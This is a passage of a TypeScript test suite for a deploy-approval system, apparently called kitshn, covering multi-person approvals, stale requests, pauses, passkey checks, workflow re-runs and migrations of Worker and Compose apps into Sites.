  stops("before its approval shows the same request, for a day", async (f) => {
    const { askId } = await f.deploy();
    f.advance(DAY - 60_000);
    expect(await f.deploy()).toMatchObject({ ok: false, askId });
    f.advance(60_001);
    const again = await f.deploy();
    expect(again).toMatchObject(asks);
    expect(again.askId).not.toBe(askId);
  });

  stops("after its approval starts within that day, and then asks again", async (f) => {
    await f.approved();
    f.advance(DAY - 60_000);
    expect(await f.deploy()).toMatchObject({ ok: true });
    const two = { "index.html": "two" };
    const askId = await f.approved(two);
    f.advance(DAY + 1);
    const again = await f.deploy(two);
    expect(again).toMatchObject(asks);
    expect(again.askId).not.toBe(askId);
  });

  for (const requestId of ["run-1", undefined])
    stops(
      `starts once for two clients at the same moment, ${requestId ? "with" : "without"} a request ID`,
      async (f) => {
        await f.approved(FILES, requestId);
        const all = await Promise.all([1, 2, 3].map(() => f.deploy(FILES, requestId)));
        expect(new Set(all.map(({ data }) => data?.revision)).size).toBe(1);
        expect(f.rows()).toBe(1);
        expect((await f.deploy(FILES, requestId)).data.revision).toBe(all[0]!.data.revision);
      },
    );

  stops("during the upload sends only what is missing, for a day after its start", async (f) => {
    await f.approved();
    const { revision } = (await f.deploy()).data;
    await f.upload(revision, { "index.html": "one" });
    f.advance(DAY - 60_000);
    // The approval ended long ago. The start used it up.
    expect((await f.deploy()).data.revision).toBe(revision);
    const missing = await f.op("bot", "release.missing", { cardId: "site", revision });
    expect(missing.data).toMatchObject({ count: 1, files: [{ path: "about.html" }] });
    expect(await f.activate(revision)).toMatchObject({ ok: false });
    expect(f.live()).toBeNull();
    await f.upload(revision, { "about.html": "who" });
    f.advance(60_001);
    expect(await f.activate(revision)).toMatchObject(CHANGED);
    expect(await f.deploy()).toMatchObject(asks);
    expect(f.live()).toBeNull();
  });

  stops("and comes back with other files is refused, and a new request ID asks", async (f) => {
    await f.approved(FILES, "run-1");
    const { revision } = (await f.deploy(FILES, "run-1")).data;
    const other = { ...FILES, "index.html": "two" };
    expect(await f.deploy(other, "run-1")).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect((await f.upload(revision, other)).map(({ ok }) => ok)).toEqual([false, true]);
    expect(await f.activate(revision, other)).toMatchObject(CHANGED);
    expect(await f.deploy(other, "run-2")).toMatchObject(asks);
  });

  /** What happens, and whether the same call can ask again after it. */
  const meanwhile: Record<string, (f: Fixture) => Promise<unknown>> = {
    "the clean-up ended it": async (f) =>
      f.sql.exec("UPDATE site_releases SET plan=json_set(plan,'$.cancelled','ended'), files=NULL"),
    "another version went live": async (f) => {
      const { revision } = (await f.deploy({ "index.html": "owner" }, undefined, "owner")).data;
      await f.upload(revision, { "index.html": "owner" }, "owner");
      expect(await f.activate(revision, { "index.html": "owner" }, "owner")).toMatchObject({ ok: true });
    },
    "the Site moved to another Room": (f) => f.op("owner", "card.move", { cardId: "site", toRoomId: "shed" }),
    "the share was removed": async (f) => f.unshare(),
    "the share got an end": async (f) => f.share(requirements, { endsAt: Date.now() + HOUR }),
    "the share got another condition": async (f) =>
      f.share(requirements.map((row) => ({ ...row, self: false }))),
    "the share covers fewer operations": async (f) => f.share(requirements, { ops: ["release.*"] }),
    "another share took its place": async (f) => {
      f.unshare();
      f.shareAll([{ id: "other", targetId: "garden", requirements }]);
    },
    "an approver lost their access": async (f) => f.dropOwner(),
  };
  for (const [what, happens] of Object.entries(meanwhile))
    stops(`while ${what} never goes live`, async (f) => {
      await f.approved();
      const { revision } = (await f.deploy()).data;
      await f.upload(revision);
      await happens(f);
      const before = f.live();
      // Exactly this text makes `kitshn publish` start a new request.
      expect((await f.upload(revision, { "index.html": "one" }))[0]).toMatchObject({
        ok: false,
        error: { message: RELEASE_CHANGED },
      });
      expect(await f.activate(revision)).toMatchObject({ ok: false, error: { code: "refused" } });
      const again = await f.deploy();
      if (["the Site moved to another Room", "the share was removed"].includes(what))
        expect(again).toMatchObject({ ok: false, error: { code: "refused" } });
      else if (what !== "an approver lost their access") expect(again).toMatchObject(asks);
      else expect(again.ok).toBe(false);
      expect(f.live()).toBe(before);
    });

  const shares: Record<string, (f: Fixture) => unknown> = {
    "somebody else got a share": (f) => f.shareWith("kim"),
    "a share of somebody else ended": (f) => f.advance(HOUR),
    "it opened to everyone": (f) => f.shareWith("everyone", { level: "view" }),
    "an approver got another share": (f) => f.shareWith("owner", { level: "control", needsPasskey: true }),
  };
  for (const [what, happens] of Object.entries(shares))
    stops(`goes on after ${what}`, async (f) => {
      if (what === "a share of somebody else ended") f.shareWith("kim", { endsAt: Date.now() + HOUR });
      const { askId } = await f.deploy();
      if (requirements.length > 1) {
        // Also between the two answers, because the page says nothing about who can open the app.
        await f.approve("owner", askId);
        if (what !== "a share of somebody else ended") f.shareWith("kim", { id: "between" });
        expect((await f.deploy()).askId).toBe(askId);
        await f.approve("jo", askId);
      } else await f.approved();
      const { revision } = (await f.deploy()).data;
      await f.upload(revision, { "index.html": "one" });
      await happens(f);
      expect((await f.deploy()).data.revision).toBe(revision);
      await f.upload(revision, { "about.html": "who" });
      expect(await f.activate(revision)).toMatchObject({ ok: true });
      expect(f.live()).toBe(revision);
    });

  stops("on its route is not confirmed on another one", async (f) => {
    await f.approved();
    const { revision } = (await f.deploy()).data;
    await f.upload(revision);
    expect(await f.activate(revision)).toMatchObject({ ok: true });
    f.sql.exec("UPDATE site_releases SET state='routing', activated='another route' WHERE current=1");
    expect(await f.activate(revision)).toMatchObject(CHANGED);
  });

  stops("during a Pause goes on after it", async (f) => {
    await f.approved(FILES, "run-1");
    const { revision } = (await f.deploy(FILES, "run-1")).data;
    const state = async () =>
      (await f.op("bot", "release.inspect", { cardId: "site", requestId: "run-1" })).data[0]?.state;
    expect(await state()).toBe("staging");
    await f.upload(revision);
    f.pause(true);
    expect(await f.activate(revision)).toMatchObject({ ok: false, error: { code: "paused" } });
    f.pause(false);
    expect(await f.activate(revision)).toMatchObject({ ok: true });
    // An approver no longer matters once it is live.
    f.dropOwner();
    expect(f.live()).toBe(revision);
    // The caller still needs a share that covers a deploy to read about it.
    f.unshare();
    const inspected = await f.op("bot", "release.inspect", { cardId: "site", requestId: "run-1" });
    expect(inspected.data).toEqual([]);
    for (const answer of [await f.deploy(FILES, "run-1"), await f.activate(revision)])
      expect(answer).toMatchObject(CHANGED);
  });
});

scenario("a call that cannot verify says so, and nobody is asked", async (f) => {
  const verify = { kind: "verification", methods: ["access-passkey"], maxAgeMs: 600_000 } as const;
  f.share([...TWO, verify], { who: "kim" });
  expect(await f.deploy(FILES, undefined, "kim")).toMatchObject({
    ok: false,
    error: { code: "refused", message: expect.stringContaining("this call can't do that") },
  });
  expect(f.requests()).toEqual([]);
});

scenario("without a share, a Card that exists and one that does not read the same", async (f) => {
  const call = async (cardId: string, more: object = {}) =>
    f.op("kim", "release.deploy", { cardId, manifest: await manifestOf(FILES, { hostnames: [], ...more }) });
  const unknown = await call("nothing");
  expect(unknown).toMatchObject({ error: { message: RELEASE_CHANGED } });
  for (const more of [{}, { runsOn: ["studio"] }, { spa: true }])
    expect(await call("site", more)).toEqual(unknown);
});

scenario("a release from before the update uses its approval up when it goes live", async (f) => {
  f.share([approval("owner")]);
  const askId = await f.approved();
  const { spec } = f.sql.exec<{ spec: string }>("SELECT spec FROM asks WHERE id=?", askId).one();
  const { revision } = (await f.deploy()).data;
  // Its request ended while the files arrived.
  f.sql.exec("UPDATE asks SET expires_at=1, spec=? WHERE id=?", spec, askId);
  await f.upload(revision);
  expect(await f.activate(revision)).toMatchObject({ ok: true });
  expect(f.sql.exec("SELECT json_extract(spec,'$.usedAt') AS at FROM asks").one()["at"]).not.toBeNull();
});

scenario("a release outlives its request, and never goes live without it", async (f) => {
  await f.approved(FILES, "run-1");
  const { revision } = (await f.deploy(FILES, "run-1")).data;
  await f.upload(revision);
  f.sql.exec("DELETE FROM request_parents");
  expect(await f.op("bot", "release.inspect", { cardId: "site", requestId: "run-1" })).toMatchObject({
    ok: true,
  });
  expect(await f.activate(revision)).toMatchObject(CHANGED);
});

// "Anyone who signs in" may open the Site, and a new upload starts a command on a machine.
const RUN = "~/bin/sort-files --all";
function withMachine(f: Fixture) {
  const data = { uploads: { enabled: true, create: "control" } };
  putCard(f.sql, card("site", { roomId: "garden", capabilities: { workload: { driver: "site" }, data } }));
  putMember(f.sql, { kind: "leaf", id: "box", verifier: "place", externalId: "box", body: {} });
  putCard(f.sql, card("box", { roomId: "shed", capabilities: { place: { name: "studio" } } }));
  f.shareWith(KERNEL_SETS.signedIn.id);
}
const handler = (f: Fixture) =>
  f.op("owner", "subscriptions.create", {
    on: "site.uploaded",
    where: { subject: "site" },
    runOn: "box",
    handler: { kind: "command", run: RUN },
  });
const opens = async (f: Fixture) =>
  f.op("bot", "release.deploy", {
    cardId: "site",
    manifest: await manifestOf(FILES, { hostnames: [], active: { uploads: { enabled: true } } }),
  });
const reads = async (f: Fixture, who: string) => {
  const { askId } = await opens(f);
  return (await f.view(who, askId!))!.effects.join("\n");
};

scenario("the lines name only what everybody who can answer may see", async (f) => {
  withMachine(f);
  expect(await handler(f)).toMatchObject({ ok: true });
  // The caller may see the machine and its command. jo may not.
  for (const cardId of ["box", "site"])
    f.shareWith("bot", { id: "bot-" + cardId, targetId: cardId, level: "control", ops: ["exec.run"] });
  for (const who of ["owner", "jo"]) {
    const text = await reads(f, who);
    expect(text).toContain("can start");
    expect(text).not.toContain(RUN);
  }
  f.share([approval("owner"), approval("kim")]);
  f.shareWith("kim", { targetKind: "room", targetId: KITSHN_ROOM_ID, level: "control" });
  expect(await reads(f, "owner")).toContain(RUN);
});

scenario("a request ends when its lines say something else, before anybody answers in vain", async (f) => {
  withMachine(f);
  const { askId } = await opens(f);
  expect(await handler(f)).toMatchObject({ ok: true });
  expect(await f.view("jo", askId!)).toBeUndefined();
  expect(f.requests()).toEqual(["stale"]);
  const again = await opens(f);
  expect(again).toMatchObject(asks);
  expect(again.askId).not.toBe(askId);
});

const url = (run: string) => "https://github.com/acme/shop/actions/runs/" + run;
const both = async (f: Fixture, askId: string | undefined) => {
  for (const who of ["owner", "jo"]) await f.approve(who, askId);
};
const byRun = (name: string, test: (f: Fixture) => Promise<void>) =>
  scenario(name, async (f) => {
    f.share(TWO, { who: "shop" });
    await test(f);
  });

byRun("the last of two approvals starts the workflow run again, and that attempt deploys once", async (f) => {
  const asked = await f.run("1");
  expect(asked).toMatchObject(asks);
  const { askId } = asked;
  await f.approve("owner", askId);
  await f.settle();
  expect(f.github.started).toEqual([]);
  await f.approve("jo", askId);
  expect(await f.view("owner", askId!)).toMatchObject({ state: "ready", run: { url: url("1") } });
  await f.settle();
  expect(f.github.started).toEqual(["1"]);
  expect(await f.view("jo", askId!)).toMatchObject({ run: { state: "started", why: null, url: url("1") } });
  // The second attempt is the same request.
  const started = await f.run("1");
  expect(started).toMatchObject({ ok: true, data: { state: "staging" } });
  expect(await f.view("jo", askId!)).not.toHaveProperty("run");
  await f.settle();
  expect(f.github.started).toEqual(["1"]);
  expect((await f.run("1")).data.revision).toBe(started.data.revision);
});

byRun("the run starts at once, without an alarm", async (f) => {
  const { askId } = await f.run("1");
  await both(f, askId);
  await expect.poll(() => f.github.started).toEqual(["1"]);
});

byRun("a run that still goes on starts again as soon as it ended", async (f) => {
  f.github.running.add("1");
  const { askId } = await f.run("1");
  await both(f, askId);
  await f.settle();
  expect(f.github.started).toEqual([]);
  expect(await f.view("jo", askId!)).toMatchObject({ run: { state: "waits" } });
  f.github.running.clear();
  f.advance(60_000);
  await f.settle();
  expect(f.github.started).toEqual(["1"]);
});

byRun("a newer run ends the older request, also one that everybody approved", async (f) => {
  f.github.running.add("9");
  const old = await f.run("9");
  await both(f, old.askId);
  const next = await f.run("10", { "index.html": "two" });
  expect(next).toMatchObject(asks);
  expect(f.requests()).toEqual(expect.arrayContaining([null, "stale"]));
  // The older run cannot take the place back, and nothing starts it.
  f.github.running.clear();
  f.advance(60_000);
  await f.settle();
  expect(f.github.started).toEqual([]);
  expect(await f.run("9")).toMatchObject({
    ok: false,
    error: { code: "refused", message: expect.stringContaining("a newer run of this repository") },
  });
  expect((await f.run("10", { "index.html": "two" })).askId).toBe(next.askId);
});

scenario("another deploy of the same agent ends its older request", async (f) => {
  await f.deploy();
  await f.deploy({ "index.html": "two" });
  expect(f.requests().filter((closed) => closed === null)).toHaveLength(1);
});

scenario("a person who only asks does not read the lines for the approvers", async (f) => {
  f.share(TWO, { who: "kim" });
  const asked = await f.deploy(FILES, undefined, "kim");
  expect(await f.view("kim", asked.askId!)).toMatchObject({ effects: [], decision: { lines: [] } });
  expect((await f.view("jo", asked.askId!))!.effects.join()).toContain("about.html");
});

scenario("a live release goes on when its caller got an ordinary share instead", async (f) => {
  f.shareWith("bot", { level: "view" });
  await f.approved(FILES, "run-1");
  const { revision } = (await f.deploy(FILES, "run-1")).data;
  await f.upload(revision);
  expect(await f.activate(revision)).toMatchObject({ ok: true });
  f.unshare();
  f.shareWith("bot", { level: "control" });
  for (const answer of [await f.deploy(FILES, "run-1"), await f.activate(revision)])
    expect(answer).toMatchObject({ ok: true, data: { revision, state: "confirmed" } });
});

scenario("a passkey setting that changed during the upload stops the last step", async (f) => {
  f.shareWith("jo", { level: "control", needsPasskey: true });
  await f.approved();
  const { revision } = (await f.deploy()).data;
  await f.upload(revision);
  // With a passkey, jo can still approve it.
  f.sql.exec("DELETE FROM wires WHERE id='jo'");
  expect((await f.deploy()).data.revision).toBe(revision);
  f.flags.passkeys = false;
  expect(await f.activate(revision)).toMatchObject(CHANGED);
  expect(f.live()).toBeNull();
});

scenario("a share that adds a warning to the page asks again, until the deploy starts", async (f) => {
  f.shareWith("jo", { targetId: "zone-example_com" });
  f.shareAll([
    { id: "zone", targetId: "zone-example_com", targetKind: "card", level: "use", requirements: TWO },
  ]);
  const site = f.releaseOf("site", { hostnames: ["site.example.com"] });
  const { askId } = await site.deploy();
  await f.approve("owner", askId);
  f.shareWith("everyone", { level: "view" });
  const next = await site.deploy();
  expect(next).toMatchObject(asks);
  expect(next.askId).not.toBe(askId);
  expect((await f.view("jo", next.askId!))!.effects.join("\n")).toContain("internet");
});

scenario("a deploy goes on when more people of a group could approve it now", async (f) => {
  putMember(f.sql, { kind: "set", id: "team", body: { name: "Team" } });
  for (const who of ["jo", "kim"]) addMemberEdge(f.sql, "team", who);
  f.share([approval("owner"), approval("team")]);
  await f.approved();
  const { revision } = (await f.deploy()).data;
  await f.upload(revision);
  f.shareWith("kim", { level: "control" });
  expect(await f.activate(revision)).toMatchObject({ ok: true });
});

scenario("a request to several people quotes a name with a space once", async (f) => {
  f.sql.exec("UPDATE cards SET name='Trip planner' WHERE id='site'");
  f.sql.exec("UPDATE rooms SET name='Old shed' WHERE id='shed'");
  f.grant("shed", "jo");
  f.shareAll([{ id: "shed", targetId: "shed", requirements: TWO }]);
  const { askId } = await f.op("bot", "card.move", { cardId: "site", toRoomId: "shed" });
  const { effects } = (await f.view("jo", askId!))!;
  expect(effects.join("\n")).toContain('"Trip planner"');
  expect(effects.join("\n")).toContain('"Old shed"');
  expect(effects.filter((text) => text.includes("\\"))).toEqual([]);
});

describe("a page under a share that needs two approvals", () => {
  const page = async (f: Fixture, requestId: string, files: Record<string, string> = FILES) => {
    const manifest = await manifestOf(files, { key: "site", hostnames: [] });
    return {
      deploy: (more: object = {}) =>
        f.op("bot", "release.deploy", { cardId: "site", requestId, manifest: { ...manifest, ...more } }),
      activate: (revision: string) => f.op("bot", "release.activate", { cardId: "site", revision, manifest }),
    };
  };
  const says = async (f: Fixture, askId?: string) =>
    (await f.view("jo", askId!))!.effects.filter((text) => !text.startsWith("Checksum"));

  scenario("asks in the words of a page: what, where, and who can open it", async (f) => {
    f.sql.exec("UPDATE cards SET name='Trip planner' WHERE id='site'");
    const { deploy } = await page(f, "one");
    const { askId } = await deploy();
    const start = ['New files for the page "Trip planner" in Garden.', "The page has no address."];
    expect(await f.view("jo", askId!)).toMatchObject({
      text: 'publish the page "Trip planner" with no address',
      decision: { headline: start[0], access: "none" },
    });
    expect(await says(f, askId)).toEqual([
      ...start,
      "Who can open it: jo, owner.",
      "Publishes 2 files.",
      "Files: about.html, index.html",
    ]);
  });

  scenario("asks again when somebody else can open it, but not once it started", async (f) => {
    const { deploy, activate } = await page(f, "one");
    const { askId } = await deploy();
    await f.approve("owner", askId);
    f.shareWith("kim");
    expect(await f.view("owner", askId!)).toMatchObject({ state: "stale" });
    const next = await deploy();
    expect(next).toMatchObject(asks);
    expect(await says(f, next.askId)).toContain("Who can open it: jo, kim, owner.");
    await both(f, next.askId);
    const { revision } = (await deploy()).data;
    await f.upload(revision);
    f.shareWith("everyone", { level: "view" });
    expect(await activate(revision)).toMatchObject({ ok: true });
    expect(await deploy()).toMatchObject({ data: { page: { version: 1 } } });
    const two = await page(f, "two", { "index.html": "two" });
    const lines = await says(f, (await two.deploy()).askId);
    expect(lines).toContain("Anyone on the internet can open it.");
    expect(lines).toContain("New since the live version was approved: Everyone.");
  });

  scenario("keeps its addresses, so new files cannot bring another one", async (f) => {
    const capabilities = { workload: { driver: "site", hostnames: ["site.example.com"] } };
    putCard(f.sql, card("site", { roomId: "garden", capabilities }));
    f.shareAll([{ id: "zone", targetId: "zone-example_com", targetKind: "card", requirements: TWO }]);
    f.shareWith("jo", { targetId: "zone-example_com" });
    const { deploy } = await page(f, "one");
    const { askId } = await deploy({ hostnames: undefined });
    expect(await says(f, askId)).toContain("Address: https://site.example.com");
    for (const hostnames of [["other.example.com"], []])
      expect((await deploy({ hostnames })).error?.message).toContain("New files keep the addresses");
    expect(f.requests()).toHaveLength(1);
  });
});

scenario("a person deploys with their own login: ask, wait, start, upload, live", async (f) => {
  f.share(TWO, { who: "kim" });
  const manifest = await manifestOf(FILES, { hostnames: [] });
  const deploy = (parent?: string) =>
    f.own("kim", "release.deploy", { cardId: "site", manifest }, parent ? { parent } : {});
  const asked = await deploy();
  expect(asked).toMatchObject({ status: 202, identityRequest: true, askId: expect.any(String) });
  for (const who of ["owner", "jo"]) await f.approve(who, asked.askId);
  const started = await deploy(asked.askId);
  expect(started).toMatchObject({ status: 200, ok: true, data: { state: "staging" } });
  const ref = { cardId: "site", revision: started.data.revision };
  for (const [path, body] of Object.entries(FILES))
    expect(await f.own("kim", "release.upload", { ...ref, path }, { body })).toMatchObject({
      status: 200,
      ok: true,
    });
  expect(await f.own("kim", "release.activate", { ...ref, manifest })).toMatchObject({
    ok: true,
    data: { state: "confirmed" },
  });
  expect(f.live()).toBe(ref.revision);
  expect(f.requests()).toEqual(["consumed"]);
});

scenario(
  "a login of a person sends no file to an operation that takes none, and no parent to another one",
  async (f) => {
    f.shareWith("kim", { targetKind: "room", targetId: "garden", level: "control" });
    const rename = { roomId: "garden", name: "Orchard" };
    expect((await f.own("kim", "room.rename", rename, { body: "file" })).status).toBe(400);
    expect(
      (await f.own("kim", "card.move", { cardId: "site", toRoomId: "shed" }, { parent: crypto.randomUUID() }))
        .status,
    ).toBe(403);
  },
);

const outcomes = (f: Fixture) =>
  f.sql
    .exec("SELECT outcome FROM request_receipts ORDER BY rowid")
    .toArray()
    .map((row) => row["outcome"]);

describe.each([
  ["no approval", []],
  ["one approval", [approval("owner")]],
  ["two approvals", TWO],
] as const)("a restart before the machine opens the files of a Site that needs %s", (_, requirements) => {
  scenario("lets the machine open them", async (f) => {
    f.share(requirements);
    const hostnames = ["site.example.com"];
    const capabilities = { workload: { driver: "site", hostnames } };
    putCard(f.sql, card("site", { roomId: "garden", placeId: "box", capabilities }));
    const site = f.releaseOf("site", { hostnames });
    const asked = await site.deploy();
    if (asked.identityRequest) await both(f, asked.askId);
    else if (asked.askId)
      await f.op("owner", "ask.answer", {
        askId: asked.askId,
        answer: "approve",
        duration: "once",
        targetScope: "card",
        opScope: "op",
      });
    const { revision } = (asked.ok ? asked : await site.deploy()).data;
    const { data } = await site.bundle(revision);
    f.restart();
    expect(await f.opens(data)).toMatchObject({ ok: true });
  });
});

describe.each([
  ["one approval", [approval("owner")]],
  ["two approvals", TWO],
] as const)("a Site on a machine under a share that needs %s", (_, requirements) => {
  const agree = async (f: Fixture, asked: Answer) => {
    if (asked.identityRequest) return both(f, asked.askId);
    const answer = {
      askId: asked.askId,
      answer: "approve",
      duration: "once",
      targetScope: "card",
      opScope: "op",
    };
    expect(await f.op("owner", "ask.answer", answer)).toMatchObject({ ok: true });
  };
  const onMachine = (f: Fixture) => {
    f.share(requirements);
    const capabilities = { workload: { driver: "site", hostnames: ["site.example.com"] } };
    putCard(f.sql, card("site", { roomId: "garden", placeId: "box", capabilities }));
    return f.releaseOf("site", { hostnames: ["site.example.com"] });
  };

  scenario("asks both once, and the machine switches once", async (f) => {
    const site = onMachine(f);
    const asked = await site.deploy();
    expect(asked).toMatchObject(asks);
    await agree(f, asked);
    const { revision } = (await site.deploy()).data;
    const first = (await site.bundle(revision)).data;
    const second = (await site.bundle(revision)).data;
    expect(await f.opens(first)).toMatchObject({ ok: false });
    expect(await f.opens(second)).toMatchObject({ ok: true });
    expect(await site.activate(revision)).toMatchObject({ ok: true, data: { state: "routing" } });
    expect(f.sites.calls.filter((name) => name === "site.activate_release")).toHaveLength(1);
    expect(f.live()).toBe(revision);
    expect((await site.deploy()).data.revision).toBe(revision);
  });

  for (const [name, change] of [
    ["the share goes", (f: Fixture) => f.unshare()],
    ["an approver leaves", (f: Fixture) => f.dropOwner()],
    ["kitshn pauses", (f: Fixture) => f.pause(true)],
    ["somebody cancels it", (f: Fixture) => f.sql.exec("DELETE FROM site_releases")],
  ] as const)
    scenario(`gives its machine nothing after ${name}`, async (f) => {
      const site = onMachine(f);
      await agree(f, await site.deploy());
      const { revision } = (await site.deploy()).data;
      const { data } = await site.bundle(revision);
      change(f);
      expect(await f.opens(data)).toMatchObject({ ok: false });
      expect((await site.activate(revision)).ok).toBe(false);
      expect(f.sites.calls).not.toContain("site.activate_release");
    });

  scenario("asks again after a rollback on the machine", async (f) => {
    const site = onMachine(f);
    const asked = await site.deploy();
    await agree(f, asked);
    f.sites.current = "20261224100000-abc1234-1a2b";
    const again = await site.deploy();
    expect(again).toMatchObject(asks);
    expect(again.askId).not.toBe(asked.askId);
  });
});

scenario("asks again when another computer is the machine of the deployer's own Site", async (f) => {
  const box = (key: string) =>
    putCard(
      f.sql,
      card("box", { roomId: "shed", capabilities: { place: { name: "box", machine: { key } } } }),
    );
  box("key-1");
  const workload = { driver: "site", hostnames: ["old.example.com"] };
  putCard(f.sql, card("msite", { roomId: "garden", placeId: "box", capabilities: { workload } }));
  f.grant("garden", "bot");
  f.shareWith("jo", { targetId: "zone-example_com" });
  f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
  const site = f.releaseOf("msite", { hostnames: ["new.example.com"] });
  const asked = await site.deploy();
  await both(f, asked.askId);
  box("key-2");
  expect((await site.deploy()).ok).toBe(false);
  expect(f.rows()).toBe(0);
});

describe("an app that turns into a Site under a share that needs two approvals", () => {
  const hostnames = ["api.example.com"];
  const mover = (f: Fixture) => {
    const capabilities = { workload: { driver: "cf-worker", script: "api", hostnames } };
    putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities }));
    return f.releaseOf("api", { move: true, hostnames });
  };

  scenario("names what goes for good, and removes it once the Site answers", async (f) => {
    const input = { cardId: "api", key: "app", hostnames: [], driver: "site" };
    expect(await f.op("bot", "deploy.ensure_card", input)).toMatchObject({
      ok: true,
      data: { created: false },
    });
    const site = mover(f);
    const asked = await site.deploy();
    expect(asked).toMatchObject(asks);
    const seen = (await f.view("jo", asked.askId!))!;
    expect(seen.effects.join("\n")).toMatch(/cf-worker → site on kitshn itself.*\nRetire Worker script api/);
    expect(seen.effects).toContain("Permanently delete any Durable Object data of the Worker");
    await both(f, asked.askId);
    const { revision } = (await site.deploy()).data;
    await site.upload(revision);
    expect(await site.activate(revision)).toMatchObject({ ok: true, data: { state: "routing" } });
    expect(f.workers.scripts.has("api")).toBe(true);
    // The app is another one now than its approvals saw, and the clean-up still goes on.
    site.route();
    expect(await site.activate(revision)).toMatchObject({ ok: true, data: { state: "confirmed" } });
    expect(f.workers.scripts.has("api")).toBe(false);
    expect(f.requests()).toEqual(["consumed"]);
  });

  scenario("ends a Compose app the same way, and keeps its volumes", async (f) => {
    const deploy = { activeRelease: "20261224100000-1a2b", retainedReleases: [], strategy: "recreate" };
    const capabilities = { workload: { driver: "compose", hostnames: ["app.example.com"], deploy } };
    putCard(f.sql, card("app", { roomId: "garden", placeId: "box", capabilities }));
    const site = f.releaseOf("app", { move: true, hostnames: ["app.example.com"] });
    const asked = await site.deploy();
    expect(asked).toMatchObject(asks);
    const { effects } = (await f.view("jo", asked.askId!))!;
    expect(effects.join("\n")).toMatch(/compose → site on kitshn itself.*\nRetire Compose/);
    expect(effects).toContain("Keep the volumes.");
    await both(f, asked.askId);
    const { revision } = (await site.deploy()).data;
    await site.upload(revision);
    expect(await site.activate(revision)).toMatchObject({ ok: true, data: { state: "routing" } });
    expect(f.sites.calls).not.toContain("compose.retire_release");
    site.route();
    expect(await site.activate(revision)).toMatchObject({ ok: true, data: { state: "confirmed" } });
    expect(f.sites.calls.filter((name) => name === "compose.retire_release")).toHaveLength(1);
  });

  scenario("asks again when the app from before is another one", async (f) => {
    const site = mover(f);
    const asked = await site.deploy();
    await both(f, asked.askId);
    f.workers.live("api", "somebody-else");
    const again = await site.deploy();
    expect(again).toMatchObject(asks);
    expect(again.askId).not.toBe(asked.askId);
  });

  scenario("removes the Worker with the approvals of the move, also after a newer version", async (f) => {
    const site = mover(f);
    await both(f, (await site.deploy()).askId);
    const { revision } = (await site.deploy()).data;
    await site.upload(revision);
    expect(await site.activate(revision)).toMatchObject({ ok: true, data: { state: "routing" } });
    const next = f.releaseOf("api", { hostnames }, { "index.html": "new" });
    const asked = await next.deploy();
    // People read only what is new. They approved the removal before.
    expect((await f.view("jo", asked.askId!))!.effects.join("\n")).not.toContain("Retire");
    await both(f, asked.askId);
    const { revision: second } = (await next.deploy()).data;
    await next.upload(second);
    expect(await next.activate(second)).toMatchObject({ ok: true, data: { state: "routing" } });
    expect(f.workers.scripts.has("api")).toBe(true);
    next.route();
    expect(await next.activate(second)).toMatchObject({ ok: true, data: { state: "confirmed" } });
    expect(f.workers.scripts.has("api")).toBe(false);
  });

  scenario("asks both when the deployer holds the Card itself, and only the Room asks", async (f) => {
    f.shareWith("bot", { targetId: "api", level: "control" });
    const site = mover(f);
    const asked = await site.deploy();
    expect(asked).toMatchObject({ ...asks, identityRequest: true });
    await both(f, asked.askId);
    const { revision } = (await site.deploy()).data;
    await site.upload(revision);
    expect(await site.activate(revision)).toMatchObject({ ok: true, data: { state: "routing" } });
    site.route();
    expect(await site.activate(revision)).toMatchObject({ ok: true, data: { state: "confirmed" } });
    expect(f.workers.scripts.has("api")).toBe(false);
  });

  scenario("asks both for a new address in a zone that only their share covers", async (f) => {
    f.shareWith("bot", { level: "control" });
    f.shareWith("jo", { targetId: "zone-example_com" });
    f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
    const site = f.releaseOf("site", { hostnames: ["site.example.com"] });
    const asked = await site.deploy();
    expect(asked).toMatchObject({ ...asks, identityRequest: true });
    await both(f, asked.askId);
    expect(await site.deploy()).toMatchObject({ ok: true, data: { revision: expect.any(String) } });
  });

  scenario(
    "asks both for the zone of a Site on a machine, also when its Card asks one of them",
    async (f) => {
      f.shareWith("bot", { level: "control", asks: "owner" });
      f.shareWith("jo", { targetId: "zone-example_com" });
      f.share(TWO, { targetKind: "card", targetId: "zone-example_com", level: "use" });
      const capabilities = { workload: { driver: "site", hostnames: ["old.example.com"] } };
      putCard(f.sql, card("site", { roomId: "garden", placeId: "box", capabilities }));
      const site = f.releaseOf("site", { hostnames: ["site.example.com"] });
      const asked = await site.deploy();
      expect(asked).toMatchObject({ ...asks, identityRequest: true });
      await both(f, asked.askId);
      expect(await site.deploy()).toMatchObject({ ok: true, data: { revision: expect.any(String) } });
    },
  );

  scenario("asks nobody for a part of it", async (f) => {
    f.share(TWO, { who: "kim", ops: ["release.deploy"] });
    // One yes covers the removal of the Worker, but no request can hold a verification now.
    f.shareWith("kim", {
      targetId: "api",
      level: "control",
      ops: ["cf-app.teardown"],
      needsPasskey: true,
      asks: "owner",
    });
    f.flags.passkeys = false;
    mover(f);
    const manifest = await manifestOf(FILES, { hostnames, move: true });
    const at = Math.floor(Date.now() / 1000);
    const step = {
      "cf-access-jwt-assertion": await accessToken(
        "step",
        { email: "kim@example.com" },
        { issuedAt: at, expiresAt: at + 300 },
      ),
    };
    const answer = await f.post(
      "kim",
      "/op/passkey/release.deploy",
      JSON.stringify({ cardId: "api", manifest }),
      step,
    );
    const refused = await answer.json<Answer>();
    expect(refused.error?.message).toContain("needs control on card:api");
    expect(f.sql.exec("SELECT id FROM asks").toArray()).toEqual([]);
    expect(f.requests()).toEqual([]);
  });

  scenario("needs the Room too, and says so", async (f) => {
    f.share(TWO, { targetKind: "card", targetId: "api" });
    const refused = await mover(f).deploy();
    expect(refused.error?.message).toContain("needs control on room:garden");
    expect(refused.error?.message).not.toContain("card:api");
    expect(f.requests()).toEqual([]);
  });
});

describe("a Compose app under a share that needs two approvals", () => {
  const deploy = { releaseTag: "r-2", previousReleaseTag: null, commit: null, imageDigest: null };
  const live = {
    kind: "exit",
    code: 0,
    signal: null,
    deploy: { ...deploy, strategy: "recreate", slot: null, retainedReleases: ["r-2"] },
  };

  scenario("asks both once, goes on after a failed build, and goes live once", async (f) => {
    const asked = await f.deployApp();
    expect(asked).toMatchObject({ ok: false, identityRequest: true, askId: expect.any(String) });
    expect((await f.view("jo", asked.askId!))!.effects).toContain("Variables: TOKEN");
    await f.approve("owner", asked.askId);
